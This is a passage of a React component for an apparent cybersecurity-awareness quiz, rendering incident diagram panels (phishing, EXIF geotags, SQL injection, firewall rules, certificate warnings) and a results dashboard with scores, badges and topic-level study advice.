                  {/* Body analysis description */}
                  <div className="text-xs text-slate-650 leading-relaxed pl-11">
                    {currentQuestion.explanation}
                  </div>

                  {/* Practical takeaway alert box */}
                  {currentQuestion.tip && (
                    <div className="bg-blue-50/40 border border-blue-105 rounded-xl p-3.5 text-xs text-slate-650 flex items-start gap-2 ml-11">
                      <Sparkles className="w-4 h-4 text-blue-600 shrink-0 mt-0.5" />
                      <div className="space-y-0.5">
                        <span className="font-bold text-slate-900 text-[11px] block">Cybersecurity Action Tip:</span>
                        <p>{currentQuestion.tip}</p>
                      </div>
                    </div>
                  )}

                </div>
              )}
            </div>

            {/* SECOND COLUMN: SECURITY SCHEMAS VISUALIZATION */}
            <div className="lg:col-span-5 space-y-5">
              <span className="text-[11px] font-mono font-bold text-slate-400 uppercase tracking-wider block text-left">Incident Diagram Schema</span>
              
              <div className="bg-slate-950 rounded-2xl p-5.5 border border-slate-850 shadow-lg text-slate-200 relative overflow-hidden space-y-4">
                {/* Visual grid overlay */}
                <div className="absolute inset-0 bg-[linear-gradient(to_right,rgba(255,255,255,0.02)_1px,transparent_1px),linear-gradient(to_bottom,rgba(255,255,255,0.02)_1px,transparent_1px)] bg-[size:16px_16px] pointer-events-none" />
                
                {/* Header Title of visual mockup */}
                <div className="flex justify-between items-center relative z-10 border-b border-white/10 pb-3">
                  <div className="flex items-center gap-2">
                    <Activity className="w-4 h-4 text-blue-500 animate-pulse" />
                    <span className="font-mono text-[10px] uppercase font-bold text-white tracking-tight">
                      {currentQuestion.visualSchema?.title || 'System Diagram Shell'}
                    </span>
                  </div>
                  <span className="text-[8px] font-mono text-white/40 uppercase">VIRTUALIZED FLOW</span>
                </div>

                {/* DYNAMIC RENDERING OF HIGH FIDELITY DIAGRAMS */}
                {currentQuestion.visualSchema?.type === 'mfa_challenge' && (
                  <div className="space-y-4 relative z-10 animate-fadeIn">
                    <div className="p-3 bg-white/5 border border-white/10 rounded-xl space-y-2">
                      <div className="flex items-center justify-between text-[10.5px]">
                        <span className="text-white/60">Verification Channel</span>
                        <span className="font-mono font-bold text-blue-400">{currentQuestion.visualSchema.data.channel || 'Database Vault API'}</span>
                      </div>
                      
                      <div className="h-0.5 bg-white/5 w-full" />
                      
                      <div className="flex items-center justify-between text-[10.5px]">
                        <span className="text-white/60">Target Service</span>
                        <span className="font-mono font-bold text-emerald-400">{currentQuestion.visualSchema.data.serviceName}</span>
                      </div>

                      {currentQuestion.visualSchema.data.timerRemaining && (
                        <>
                          <div className="h-0.5 bg-white/5 w-full" />
                          <div className="flex items-center justify-between text-[10.5px]">
                            <span className="text-white/60">Time-window Remaining</span>
                            <span className="font-mono text-amber-500 font-extrabold">{currentQuestion.visualSchema.data.timerRemaining}s</span>
                          </div>
                          
                          {/* Simulated Countdown */}
                          <div className="w-full bg-white/10 h-1 rounded-full overflow-hidden">
                            <div className="bg-amber-500 h-full w-[60%] animate-pulse" />
                          </div>
                        </>
                      )}
                    </div>

                    <div className="p-3 bg-blue-500/10 border border-blue-500/20 rounded-xl flex items-center gap-2.5">
                      <Smartphone className="w-5 h-5 text-blue-400 shrink-0" />
                      <div className="text-left">
                        <p className="text-[10px] font-bold text-white leading-tight">Device Authorization Verified</p>
                        <p className="text-[9px] text-white/50 leading-none mt-0.5">{currentQuestion.visualSchema.data.deviceLinked || 'Secured Hardware Node'}</p>
                      </div>
                    </div>
                  </div>
                )}

                {currentQuestion.visualSchema?.type === 'phishing_mail' && (
                  <div className="space-y-3.5 relative z-10 animate-fadeIn text-left text-[11px]">
                    <div className="bg-white/5 border border-white/10 rounded-xl p-3.5 space-y-2.5">
                      <div className="space-y-1 border-b border-white/5 pb-2.5">
                        <div className="flex justify-between">
                          <span className="text-white/40">Sender Header:</span>
                          <span className="font-mono text-amber-400 font-bold">{currentQuestion.visualSchema.data.expandedEmail}</span>
                        </div>
                        <div className="flex justify-between">
                          <span className="text-white/40">Visual Label:</span>
                          <span className="text-white/80">{currentQuestion.visualSchema.data.displayName}</span>
                        </div>
                      </div>

                      <div className="p-2.5 bg-rose-500/10 border border-rose-500/20 rounded-lg space-y-1">
                        <div className="flex items-center gap-1.5 text-rose-400 font-bold">
                          <AlertTriangle className="w-3.5 h-3.5 shrink-0" />
                          <p className="text-[10px] uppercase font-mono tracking-wider">Unverified Redirect Path</p>
                        </div>
                        <p className="font-mono text-[9.5px] text-white/90 break-all">{currentQuestion.visualSchema.data.revealedUrl || 'N/A'}</p>
                      </div>
                    </div>

                    <p className="text-[10px] leading-relaxed text-white/40 pl-1">
                      💡 Auditing underlying target destinations exposes spoofs immediately. Safe browser states remain isolated from direct payload wires.
                    </p>
                  </div>
                )}

                {currentQuestion.visualSchema?.type === 'shared_photo' && (
                  <div className="space-y-3.5 relative z-10 animate-fadeIn text-left text-[11px]">
                    <div className="bg-white/5 border border-white/10 rounded-xl p-3.5 space-y-2.5 relative">
                      {/* Photo graphic mockup */}
                      <div className="h-28 bg-gradient-to-tr from-slate-900 via-slate-800 to-indigo-950 rounded-lg flex flex-col items-center justify-center border border-white/5 relative overflow-hidden p-3 text-center">
                        <div className="absolute right-2 top-2 w-3.5 h-3.5 rounded-full bg-blue-500/30 animate-pulse border border-blue-400" />
                        <span className="text-[10px] font-mono text-cyan-300 font-bold tracking-wider mb-1">
                          [SIMULATED SOCIAL SCREENSHOT]
                        </span>
                        {currentQuestion.visualSchema.data.imageFile && (
                          <div className="text-[10px] font-mono text-slate-400">
                            File Target: <span className="text-pink-400 font-bold">{currentQuestion.visualSchema.data.imageFile}</span>
                          </div>
                        )}
                      </div>

                      {currentQuestion.visualSchema.data.elementsCaptured ? (
                        <div className="space-y-1.5">
                          <span className="text-[9.5px] uppercase font-mono text-slate-400 font-bold">Extracted Vulnerable Artifacts</span>
                          <div className="flex flex-wrap gap-1.5">
                            {currentQuestion.visualSchema.data.elementsCaptured.map((el: string, i: number) => (
                              <span key={i} className="bg-rose-500/10 border border-rose-500/20 text-rose-400 font-mono text-[8.5px] px-2 py-0.5 rounded font-bold">
                                {el}
                              </span>
                            ))}
                          </div>
                        </div>
                      ) : (
                        <div className="space-y-2 border-t border-white/5 pt-2 font-mono">
                          <span className="text-[9.5px] uppercase text-amber-400 font-bold block">// EXPOSED EXIF GEOTAG RECORDS DETECTED</span>
                          <div className="grid grid-cols-1 gap-1 text-[10px] text-slate-300 bg-black/30 p-2 rounded border border-white/5 text-left">
                            <div>Latitude: <span className="text-white font-bold">{currentQuestion.visualSchema.data.lat || 'N/A'}</span></div>
                            <div>Longitude: <span className="text-white font-bold">{currentQuestion.visualSchema.data.lng || 'N/A'}</span></div>
                            <div>Captured At: <span className="text-white/60">{currentQuestion.visualSchema.data.dateTime || 'N/A'}</span></div>
                          </div>
                          <span className="text-[9px] text-white/40 block leading-tight text-left">
                            💡 Threat researchers extract latitude and longitude records directly from raw social image strings using EXIF tools.
                          </span>
                        </div>
                      )}
                    </div>
                  </div>
                )}

                {currentQuestion.visualSchema?.type === 'sql_vulnerability' && (
                  <div className="space-y-4 relative z-10 text-left text-[10.5px] animate-fadeIn">
                    <div className="p-3 bg-slate-900 border border-white/10 rounded-xl font-mono space-y-2">
                      <span className="text-[8.5px] uppercase font-bold text-blue-400 block tracking-wider">CODE SNIPPET ANALYSIS</span>
                      <pre className="text-white/80 whitespace-pre-wrap break-all leading-relaxed leading-normal bg-black/40 p-2.5 rounded border border-white/5">
                        {currentQuestion.visualSchema.data.vulnerableCode}
                      </pre>
                    </div>

                    {currentQuestion.visualSchema.data.maliciousPayload && (
                      <div className="p-3 bg-rose-500/10 border border-rose-500/20 rounded-xl space-y-1.5">
                        <div className="flex items-center gap-1.5 text-rose-400 font-bold">
                          <ShieldAlert className="w-3.5 h-3.5 shrink-0" />
                          <span className="text-[9.5px] font-mono uppercase font-black uppercase tracking-wider">SQL Injection Attack Vector</span>
                        </div>
                        <p className="font-mono text-white/80 bg-black/20 p-1.5 rounded text-[10px]">{currentQuestion.visualSchema.data.maliciousPayload}</p>
                      </div>
                    )}
                  </div>
                )}

                {currentQuestion.visualSchema?.type === 'network_rules' && (
                  <div className="space-y-4 relative z-10 animate-fadeIn text-left text-[10.5px]">
                    {currentQuestion.visualSchema.data.activeRules && (
                      <div className="bg-white/5 border border-white/10 rounded-xl divide-y divide-white/10">
                        {currentQuestion.visualSchema.data.activeRules.map((rule: any, i: number) => (
                          <div key={i} className="p-2.5 flex justify-between items-center bg-black/10">
                            <div className="space-y-0.5">
                              <span className="font-mono text-white/50 text-[9px] block">RULE {rule.index} • PORT {rule.port}</span>
                              <span className="font-bold text-white text-[11px] font-sans">{rule.service}</span>
                            </div>

                            <span className={`font-mono text-[9px] font-bold uppercase tracking-wider px-2 py-0.5 rounded ${
                              rule.policy.includes('ALLOW') 
                                ? 'bg-emerald-500/10 border border-emerald-500/20 text-emerald-400' 
                                : 'bg-rose-500/10 border border-rose-500/20 text-rose-400'
                            }`}>
                              {rule.policy}
                            </span>
                          </div>
                        ))}
                      </div>
                    )}

                    {currentQuestion.visualSchema.data.detectedSsids && (
                      <div className="space-y-2.5">
                        <span className="text-[9px] font-mono text-slate-400 font-bold uppercase tracking-wider block">AIRWAVES WIFI GATEWAY SCANNER</span>
                        <div className="space-y-2">
                          {currentQuestion.visualSchema.data.detectedSsids.map((network: any, i: number) => (
                            <div key={i} className="p-2.5 bg-white/5 border border-white/10 rounded-xl flex justify-between items-center">
                              <div className="space-y-0.5">
                                <span className="font-bold text-white text-[11.5px]">{network.ssid}</span>
                                <span className="text-white/45 text-[9px] block font-mono">Sec: {network.security}</span>
                              </div>
                              <span className={`text-[8.5px] font-mono uppercase font-bold tracking-wider px-2 py-0.5 rounded ${
                                network.security.includes('Verified') 
                                  ? 'bg-emerald-500/10 border border-emerald-500/20 text-emerald-400' 
                                  : 'bg-rose-500/10 border border-rose-500/20 text-rose-400 animate-pulse'
                              }`}>
                                {network.security.includes('Verified') ? 'Secure' : 'WARNING'}
                              </span>
                            </div>
                          ))}
                        </div>
                      </div>
                    )}
                  </div>
                )}

                {currentQuestion.visualSchema?.type === 'hacker_log_lateral' && (
                  <div className="space-y-4 relative z-10 text-left text-[11px] animate-fadeIn font-mono">
                    <div className="p-3 bg-slate-900 border border-white/15 rounded-xl space-y-2">
                      <div className="flex justify-between text-white/50 text-[8.5px]">
                        <span>LOG CAPTURE CORE #12</span>
                        <span>STATUS: COMPROMISED</span>
                      </div>
                      
                      <div className="bg-black/40 p-2 rounded border border-white/5 text-[9.5px] leading-relaxed space-y-1">
                        <p className="text-rose-400">[ALERT] Lateral propagation attempts detected on active subnets.</p>
                        <p>Source Node: <span className="text-white font-bold">{currentQuestion.visualSchema.data.sourceNode}</span></p>
                        <p className="text-white/70">Targets probed: {currentQuestion.visualSchema.data.portsTargeted}</p>
                      </div>
                    </div>
                  </div>
                )}

                {currentQuestion.visualSchema?.type === 'insecure_connection_ssl' && (
                  <div className="space-y-4 relative z-10 animate-fadeIn text-left text-[11px]">
                    <div className="bg-white/5 border border-white/15 rounded-xl p-3.5 space-y-3">
                      <div className="p-2.5 bg-rose-500/10 border border-rose-500/25 rounded-lg space-y-1">
                        <div className="flex items-center gap-1.5 text-rose-400 font-bold">
                          <ShieldAlert className="w-3.5 h-3.5" />
                          <span className="text-[10px] font-mono uppercase tracking-wider">Browser Mismatch Flag</span>
                        </div>
                        <p className="font-mono text-[10px] text-white/90">{currentQuestion.visualSchema.data.warningCode || 'NET::ERR_CERT_AUTHORITY_INVALID'}</p>
                      </div>

                      <div className="space-y-1.5 font-mono text-[10px]">
                        <div className="flex justify-between">
                          <span className="text-white/40">Request Site:</span>
                          <span className="text-white/80">{currentQuestion.visualSchema.data.targetHost || 'university-portal.in'}</span>
                        </div>
                        <div className="flex justify-between">
                          <span className="text-white/40">Presented Authority:</span>
                          <span className="text-amber-400 font-bold text-right">{currentQuestion.visualSchema.data.issuedBy || 'Rogue Interception'}</span>
                        </div>
                        {currentQuestion.visualSchema.data.expectedIssuer && (
                          <div className="flex justify-between">
                            <span className="text-white/40">Verified Issuer:</span>
                            <span className="text-emerald-400 text-right">{currentQuestion.visualSchema.data.expectedIssuer}</span>
                          </div>
                        )}
                      </div>
                    </div>
                  </div>
                )}

                {!currentQuestion.visualSchema && (
                  <div className="h-40 flex flex-col items-center justify-center text-center space-y-2 relative z-10">
                    <Sliders className="w-10 h-10 text-white/20 animate-pulse" />
                    <div className="space-y-1">
                      <p className="font-mono text-[10px] uppercase font-bold text-white/40">Diagnostic Audit Shell</p>
                      <p className="text-[10px] text-white/50 max-w-xs mx-auto">Evaluating specific scenario mechanics. Select your tactical reply on the left panel to trigger authorization validation tests.</p>
                    </div>
                  </div>
                )}

                {/* Footer brand info */}
                <div className="pt-3 border-t border-white/10 flex justify-between items-center text-[8.5px] font-mono text-white/30 relative z-10">
                  <span>SANDBOX_ID // CS_COMPLY_2026</span>
                  <span>ENCRYPTED CHANNEL SECURE</span>
                </div>
              </div>
            </div>

          </div>
        </div>
      )}


      {/* ======================= COMPREHENSIVE COMPLETION RESULTS DASHBOARD ======================= */}
      {quizState === 'results' && lastQuizResult && (
        <div id="quiz_results_dashboard" className="max-w-3xl mx-auto space-y-6 animate-fadeIn">
          
          {/* TOP CINEMATIC RATING CARD */}
          <div className="bg-white border border-slate-200 rounded-2xl p-7 shadow-xs relative overflow-hidden flex flex-col md:flex-row items-center justify-between gap-6">
            <div className="absolute left-0 top-0 w-80 h-80 bg-blue-50/20 rounded-full filter blur-3xl pointer-events-none -ml-20 -mt-20" />
            
            <div className="space-y-3.5 text-center md:text-left relative z-10">
              <span className={`text-[10px] font-mono font-bold tracking-widest px-2.5 py-1 rounded border uppercase ${
                lastQuizResult.scorePercent >= 60 
                  ? 'bg-emerald-50 text-emerald-700 border-emerald-100' 
                  : 'bg-rose-50 text-rose-700 border-rose-100'
              }`}>
                {lastQuizResult.scorePercent >= 60 ? 'Access Passed' : 'Revise and Reaccess'}
              </span>
              
              <div className="space-y-1">
                <span className="text-[10px] font-mono text-slate-400 uppercase font-bold tracking-wider block">COMPLIANCE REVIEW FOR:</span>
                <h2 className="text-xl font-extrabold text-slate-900 tracking-tight leading-tight">
                  {lastQuizResult.quiz.title}
                </h2>
              </div>

              <p className="text-xs text-slate-500 max-w-lg leading-relaxed">
                {lastQuizResult.scorePercent >= 60 
                  ? 'Excellent execution. Your security decisions comply perfectly with standard NIST frameworks. Continuous validation keeps networks isolated from potential threats.'
                  : 'Your access exposed structural security vulnerabilities. Review the explanations, learn the defensive principles, and attempt the check again to log a passing score.'}
              </p>
            </div>

            {/* Cinematic Score Radial Mock */}
            <div className="flex flex-col items-center shrink-0 relative z-10">
              <div className="w-28 h-28 rounded-full border-4 border-slate-100 flex flex-col items-center justify-center relative shadow-xs bg-slate-50/20">
                
                {/* Visual colored borders representing scores */}
                <div className={`absolute inset-0 rounded-full border-4 -m-1 transition-all duration-700 ${
                  lastQuizResult.scorePercent >= 80 
                    ? 'border-emerald-500' 
                    : lastQuizResult.scorePercent >= 60
                      ? 'border-blue-500'
                      : 'border-rose-500'
                }`} />

                <span className="text-3xl font-extrabold text-slate-900 tracking-tighter leading-none">
                  {lastQuizResult.scorePercent}%
                </span>
                <span className="text-[9.5px] font-mono text-slate-400 font-bold uppercase mt-1">GRADE ACHVD</span>
              </div>
            </div>
          </div>

          {/* DETAILED STATISTICS ROWS */}
          <div className="grid grid-cols-1 md:grid-cols-3 gap-6">
            
            {/* Stats Card 1: Answers */}
            <div className="bg-white border border-slate-200 rounded-xl p-5 text-left space-y-2.5">
              <div className="flex items-center justify-between">
                <span className="text-[9.5px] font-mono font-bold text-slate-400 uppercase block tracking-wider">Metrics Breakdown</span>
                <CheckCircle2 className="w-4 h-4 text-slate-450" />
              </div>
              
              <div className="flex items-baseline gap-1.5 pt-1">
                <span className="text-3xl font-extrabold text-slate-900 leading-none">
                  {lastQuizResult.correctCount}
                </span>
                <span className="text-xs text-slate-400 font-semibold">
                  out of {lastQuizResult.totalCount} correct
                </span>
              </div>

              <div className="w-full bg-slate-100 h-1.5 rounded-full overflow-hidden">
                <div 
                  className={`h-full rounded-full transition-all duration-500 ${
                    lastQuizResult.scorePercent >= 60 ? 'bg-emerald-500' : 'bg-rose-500'
                  }`}
                  style={{ width: `${lastQuizResult.scorePercent}%` }}
                />
              </div>
            </div>

            {/* Stats Card 2: Rewards */}
            <div className="bg-white border border-slate-200 rounded-xl p-5 text-left space-y-2.5">
              <div className="flex items-center justify-between">
                <span className="text-[9.5px] font-mono font-bold text-slate-400 uppercase block tracking-wider">Simulated Rewards</span>
                <Award className="w-4 h-4 text-blue-600 animate-bounce" />
              </div>

              <div className="flex items-baseline gap-1.5 pt-1">
                <span className="text-3xl font-extrabold text-blue-600 leading-none">
                  +{lastQuizResult.xpEarned}
                </span>
                <span className="text-xs text-slate-400 font-semibold">XP Points logged</span>
              </div>

              <p className="text-[9.5px] font-mono text-slate-400 leading-none">
                {lastQuizResult.wasCompletedBefore 
                  ? 'Previously completed quiz (XP is only awarded on the first completion)' 
                  : lastQuizResult.scorePercent >= 60
                    ? 'Compliance bonus is securely committed.'
                    : 'Achieve at least 60% score to gain compliance XP.'}
              </p>
            </div>

            {/* Stats Card 3: Status */}
            <div className="bg-white border border-slate-200 rounded-xl p-5 text-left space-y-2.5">
              <div className="flex items-center justify-between">
                <span className="text-[9.5px] font-mono font-bold text-slate-400 uppercase block tracking-wider">Profile Badges</span>
                <Sparkles className="w-4 h-4 text-amber-500" />
              </div>

              {lastQuizResult.scorePercent >= 60 ? (
                <div className="flex items-center gap-2 pt-1">
                  <div className="w-8 h-8 rounded-full bg-blue-50 border border-blue-100 flex items-center justify-center shrink-0">
                    <Check className="w-4 h-4 text-blue-600" />
                  </div>
                  <div className="space-y-0.5 text-left">
                    <p className="text-xs font-extrabold text-slate-900 leading-none">NIST Verified</p>
                    <p className="text-[9px] text-slate-500 leading-none mt-0.5">Committed securely</p>
                  </div>
                </div>
              ) : (
                <div className="flex items-center gap-2 pt-1">
                  <div className="w-8 h-8 rounded-full bg-slate-100 flex items-center justify-center shrink-0">
                    <Lock className="w-4 h-4 text-slate-440" />
                  </div>
                  <div className="space-y-0.5 text-left">
                    <p className="text-xs font-bold text-slate-500 leading-none">Uncertified Lock</p>
                    <p className="text-[9px] text-slate-400 leading-none mt-0.5">Verify score to unlock</p>
                  </div>
                </div>
              )}

              <p className="text-[9.5px] font-mono text-slate-400 leading-none">
                {lastQuizResult.scorePercent >= 60 ? 'Awarded the Compliance badge!' : 'Fails requirements constraint block.'}
              </p>
            </div>

          </div>

          {/* DYNAMIC TOPIC-WISE PERFORMANCE & LEARNING RECOMMENDATIONS BENTO CARD */}
          <div className="bg-slate-900 text-slate-200 border border-slate-800 rounded-2xl p-6 text-left space-y-5 shadow-lg relative overflow-hidden">
            <div className="absolute right-0 bottom-0 w-64 h-64 bg-slate-800/40 rounded-full filter blur-2xl pointer-events-none" />
            
            <div className="space-y-1.5 relative z-10">
              <span className="text-[9.5px] font-mono font-bold text-blue-450 tracking-widest uppercase block">NIST SP-800-53 ALIGNED SCOPING DIAGNOSTIC</span>
              <h3 className="text-base font-extrabold text-white leading-tight">Advanced Topic Performance & Defensive Advice</h3>
              <p className="text-xs text-slate-400">Granular skill indicators compiled from your selected answers, with matching educational materials and active campaigns.</p>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-2 gap-5 relative z-10">
              
              {/* Left Column: Topic Scores Breakdown */}
              <div className="space-y-3.5 bg-slate-800/50 p-4 border border-slate-700/50 rounded-xl">
                <span className="text-[10px] font-mono font-black text-slate-400 uppercase tracking-widest block border-b border-slate-700 pb-1.5">Topic Diagnostics Score</span>
                
                <div className="space-y-3">
                  {(() => {
                    // Compile performance across topics dynamically
                    const topicsDict: Record<string, { total: number; correct: number }> = {};
                    lastQuizResult.shuffledQuestions.forEach(q => {
                      let tag = "Defensive Cyber Controls";
                      const text = q.q.toLowerCase();
                      if (text.includes("phish") || text.includes("email") || text.includes("social")) {
                        tag = "Social Engineering Defenses";
                      } else if (text.includes("malware") || text.includes("compromise") || text.includes("infected") || text.includes("backdoor")) {
                        tag = "Malicious Program Containment";
                      } else if (text.includes("nmap") || text.includes("port") || text.includes("scanning")) {
                        tag = "Ports Security & Network Intel";
                      } else if (text.includes("ssl") || text.includes("tls") || text.includes("web") || text.includes("encryption")) {
                        tag = "Encryption & Web Transport Layer";
                      }

                      if (!topicsDict[tag]) {
                        topicsDict[tag] = { total: 0, correct: 0 };
                      }
                      topicsDict[tag].total++;
                      if (userAnswers[q.id] === q.correct) {
                        topicsDict[tag].correct++;
                      }
                    });

                    return Object.entries(topicsDict).map(([tagName, stats]) => {
                      const topicPercent = Math.round((stats.correct / stats.total) * 100);
                      const isWeak = topicPercent < 80;
                      return (
                        <div key={tagName} className="space-y-1">
                          <div className="flex justify-between items-center text-xs font-bold">
                            <span className="text-white truncate max-w-[200px]">{tagName}</span>
                            <span className={`font-mono ${isWeak ? 'text-amber-500' : 'text-emerald-500'}`}>
                              {stats.correct}/{stats.total} ({topicPercent}%)
                            </span>
                          </div>
                          <div className="w-full bg-slate-750 h-1.5 rounded-full overflow-hidden">
                            <div 
                              className={`h-full rounded-full transition-all duration-300 ${isWeak ? 'bg-amber-500' : 'bg-emerald-500'}`}
                              style={{ width: `${topicPercent}%` }}
                            />
                          </div>
                        </div>
                      );
                    });
                  })()}
                </div>
              </div>

              {/* Right Column: Tailored Defensive Advice & Campaign Paths */}
              <div className="space-y-3.5 bg-slate-800/50 p-4 border border-slate-700/50 rounded-xl text-xs">
                <span className="text-[10px] font-mono font-black text-slate-400 uppercase tracking-widest block border-b border-slate-700 pb-1.5">Actionable Educational Recommendations</span>
                
                <div className="space-y-3 font-sans leading-relaxed text-slate-300">
                  {/* Dynamic advice based on score percent */}
                  {lastQuizResult.scorePercent >= 80 ? (
                    <div className="space-y-2">
                      <p className="text-emerald-400 font-extrabold flex items-center gap-1 leading-none uppercase text-[10px]">
                        <Check className="w-3.5 h-3.5" /> High-Fidelity Knowledge Verified
                      </p>
                      <p className="text-[11px] text-slate-350">You have completed this access module with high accuracy. Maintain your reflex mechanics by executing advanced exercises in the Sandboxed simulators!</p>
                      <div className="p-2 border border-blue-900 bg-blue-950/40 rounded text-[10.5px] text-blue-300 font-bold">
                        Suggested Playbook: Run any Active Attack Emulation scenario on the Main Control Console.
                      </div>
                    </div>
                  ) : (
                    <div className="space-y-2">
                      <p className="text-amber-400 font-extrabold flex items-center gap-1 leading-none uppercase text-[10px]">
                        <AlertCircle className="w-3.5 h-3.5" /> Granular Weak Areas Detected
                      </p>
                      <p className="text-[11px] text-slate-350 font-medium">To overcome vulnerabilities highlighted in your diagnostics, we heavily advise completing the corresponding educational activities:</p>
                      
                      <div className="space-y-2 pt-1">
                        <div className="p-2 bg-slate-900 border border-slate-700 rounded text-[11px]">
                          <span className="font-mono text-[9px] uppercase text-blue-400 block font-black">Animation Campaign Path</span>
                          <span className="text-slate-200 font-bold">Story & Campaigns Course:</span> Watch the dynamic animated scenario corresponding to this quiz topic with synchronized audio and interactive decision gates!
                        </div>
                        <div className="p-2 bg-slate-900 border border-slate-700 rounded text-[11px]">
                          <span className="font-mono text-[9px] uppercase text-emerald-400 block font-black">NIST Frameworks Materials</span>
                          <span className="text-slate-200 font-bold">Academic Core:</span> Read the NIST Special Publication 800-53 security controls regarding multi-layered secure isolation.
                        </div>
                      </div>
                    </div>
                  )}
                </div>
              </div>

            </div>
          </div>

          {/* DYNAMIC TOPICS REVIEW LIST */}
          <div className="bg-white border border-slate-200 rounded-2xl p-6.5 text-left space-y-4">
            <span className="text-[11px] font-mono font-bold text-slate-400 uppercase tracking-wider block">Diagnostics Audit Review Portfolio</span>
            
            <div className="space-y-3.5">
              {lastQuizResult.shuffledQuestions.map((q, idx) => {
                const selectedAns = userAnswers[q.id];
                const isCorrect = selectedAns === q.correct;
                
                return (
                  <div key={q.id} className="p-4 bg-slate-50/65 border border-slate-200/80 rounded-xl space-y-3">
                    <div className="flex justify-between items-start gap-4">
                      <div className="space-y-1 text-left">
                        <span className="font-mono text-[9px] text-slate-450 uppercase tracking-widest block">QUESTION {idx + 1} STATEMENT</span>
                        <p className="text-xs font-bold text-slate-900 leading-relaxed">{q.q}</p>
                      </div>
                      
                      <span className={`px-2.5 py-1 rounded font-mono text-[9px] font-bold uppercase shrink-0 ${
                        isCorrect 
                          ? 'bg-emerald-50 border border-emerald-150 text-emerald-700' 
                          : 'bg-rose-50 border border-rose-150 text-rose-700'
                      }`}>
                        {isCorrect ? 'COMPLIANT' : 'VULNERABLE'}
                      </span>
                    </div>

                    <div className="grid grid-cols-1 md:grid-cols-2 gap-4 pt-1.5 border-t border-slate-100/70 text-[11px] leading-relaxed text-left">
                      <div>
                        <span className="text-[9px] font-mono text-slate-400 uppercase block mb-0.5">COMPLIANT DEFENSIVE ANSWER</span>
                        <p className="text-slate-700 font-semibold">{q.options[q.correct]}</p>
                      </div>
                      {!isCorrect && (
                        <div>
                          <span className="text-[9px] font-mono text-rose-455 uppercase block mb-0.5 font-bold">YOUR VULNERABLE DISPATCH</span>
                          <p className="text-rose-600 font-medium">{q.options[selectedAns] || 'Blank Submission'}</p>
                        </div>
                      )}
                    </div>

                    {/* Concise tip */}
                    <div className="pl-4 border-l-2 border-slate-300 text-[10.5px] text-slate-500 leading-relaxed font-sans pt-0.5 text-left">
                      <span className="font-bold text-slate-800">Review insight:</span> {q.explanation}
                    </div>

                  </div>
                );
              })}
            </div>
          </div>

          {/* FINAL BOTTOM PATH ACTIONS */}
          <div className="bg-white border border-slate-200 rounded-2xl p-5 flex flex-col sm:flex-row justify-between items-center gap-4">
            
            <button
              onClick={exitToCatalog}
              className="px-5 py-2.5 text-xs font-bold text-slate-600 hover:text-slate-900 transition flex items-center gap-1 cursor-pointer"
            >
              <ArrowLeft className="w-4 h-4" />
              Return to Catalog
            </button>

            <div className="flex items-center gap-3">
              <button
                onClick={restartQuiz}
                className="flex items-center gap-1.5 px-5 py-2.5 text-xs font-extrabold border border-slate-200 rounded-xl hover:bg-slate-50 transition cursor-pointer"
              >
                <RotateCcw className="w-4 h-4" />
                Retry Access
              </button>

              {lastQuizResult.scorePercent >= 60 && (
                <button
                  onClick={exitToCatalog}
                  className="flex items-center gap-1 px-5 py-2.5 rounded-xl bg-blue-600 hover:bg-blue-700 text-white text-xs font-bold shadow-xs transition cursor-pointer"
                >
                  Unlock Next Access
                  <ChevronRight className="w-4 h-4" />
                </button>
              )}
            </div>

          </div>

        </div>
      )}

    </div>
  );
}
